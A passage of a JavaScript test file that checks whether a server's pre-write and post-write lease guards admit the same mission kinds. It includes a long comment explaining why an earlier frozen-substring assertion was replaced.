 * `mission.kind === MACHINE_QUEUE_KIND || isFleetMission(mission)` and required
 * it twice inside the step/steps block. `_shared/mission-kinds.ts` names the
 * bug in both directions:
 *
 *   - a GOOD refactor that replaces both call sites with one shared predicate
 *     (e.g. `isLeasedQueueKind(mission)`) makes the frozen substring vanish
 *     from the source entirely — zero matches, test goes red over a change
 *     that made the code MORE correct, not less;
 *   - a REAL regression that drops `scan_queue` from exactly one of the two
 *     call sites — the actual historic bug fixed at `8b3c712` — leaves the
 *     frozen substring intact at BOTH sites (it never mentioned scan_queue in
 *     the first place), so the old assertion stays green over the defect it
 *     was written to catch. That is `a-check-that-ceased-to-exist`, and it is
 *     the third guard-that-enforces-the-defect found in this thread.
 *
 * THE FIX: extract whatever boolean expression the shipped code actually
 * guards each of the two refusals with (`lib/enclosing-if.mjs` — an outermost
 * `if (...) { }` around a stable anchor STRING, never the expression's own
 * text), assert the two are the SAME expression to EACH OTHER rather than to
 * a copy frozen here, and then COMPILE and RUN that expression against real
 * mission fixtures for all three leased kinds. Both checks survive a refactor
 * to a shared predicate (the two call sites would still read identically to
 * each other, and the compiled predicate would still admit all three kinds);
 * both still catch a kind quietly dropped from one call site and not the
 * other, because that is exactly what "equal to each other" and "admits
 * scan_queue" stop being true of.
 */
describe("a fleet's steps are written only by the machine holding its lease", () => {
  const STEP_BLOCK = (() => {
    const at = REPORT_CODE.indexOf('action === "step" || action === "steps"');
    return REPORT_CODE.slice(at, REPORT_CODE.indexOf('action === "release"', at));
  })();

  const PRE_ANCHOR = "claim_token required for machine_queue steps";
  const POST_ANCHOR = "claim lease lost during step write";

  const preCond = outermostIfCondition(STEP_BLOCK, PRE_ANCHOR);
  const postCondRaw = outermostIfCondition(STEP_BLOCK, POST_ANCHOR);
  // The post-write gate additionally requires a claim_token on the request
  // (`&& body.claim_token`) — a separate question from WHICH KINDS are
  // leased, and stripped before the two are compared.
  const postCond = postCondRaw.replace(/&&\s*body\.claim_token\s*$/, "");

  /* `withModuleBindings` adds every export of mission-kinds.ts that is not
   * already named below — including a predicate that does not exist yet. That
   * module's own comment names itself as where a shared predicate replacing
   * both call sites "belongs, beside these literals" — so the day it lands
   * there, this file's bindings pick it up with no edit here required. */
  const { names: BINDING_NAMES, values: BINDING_VALUES } = withModuleBindings(
    {
      names: ["mission", "MACHINE_QUEUE_KIND", "isFleetMission", "isScanMission"],
      values: [claim.MACHINE_QUEUE_KIND, fs_.isFleetMission, repoScan.isScanMission],
    },
    missionKinds,
  );
  const preGuard = (mission) => compileBooleanExpr(preCond, BINDING_NAMES)(mission, ...BINDING_VALUES);
  const postGuard = (mission) => compileBooleanExpr(postCond, BINDING_NAMES)(mission, ...BINDING_VALUES);

  it("both refusals exist, each inside its own if (...) { }", () => {
    assert.match(STEP_BLOCK, new RegExp(PRE_ANCHOR));
    assert.match(STEP_BLOCK, new RegExp(POST_ANCHOR));
  });

  it("the pre-write lease check and the post-write heartbeat guard the SAME set of kinds — "
    + "compared to each other, not to a string frozen in this file", () => {
    assert.equal(
      normalizeExpr(preCond),
      normalizeExpr(postCond),
      "the pre-write gate and the post-write re-check must cover identical kinds; if a kind is "
        + "added to one and not the other, one of the two guards is now wrong — see mission-kinds.ts",
    );
  });

  for (const [name, mission, leased] of [
    ["machine_queue", { kind: claim.MACHINE_QUEUE_KIND }, true],
    ["fleet_queue", { kind: "fleet_queue" }, true],
    ["scan_queue (8b3c712 — this one was missing from the post-write side)", { kind: "scan_queue" }, true],
    ["a plain CLI mission (not a leased kind)", { kind: null }, false],
  ]) {
    it(`${name}: pre-write and post-write agree it is ${leased ? "" : "NOT "}a leased kind`, () => {
      assert.equal(preGuard(mission), leased, "pre-write gate");
      assert.equal(postGuard(mission), leased, "post-write gate — the historic gap was exactly here");
    });
  }
});
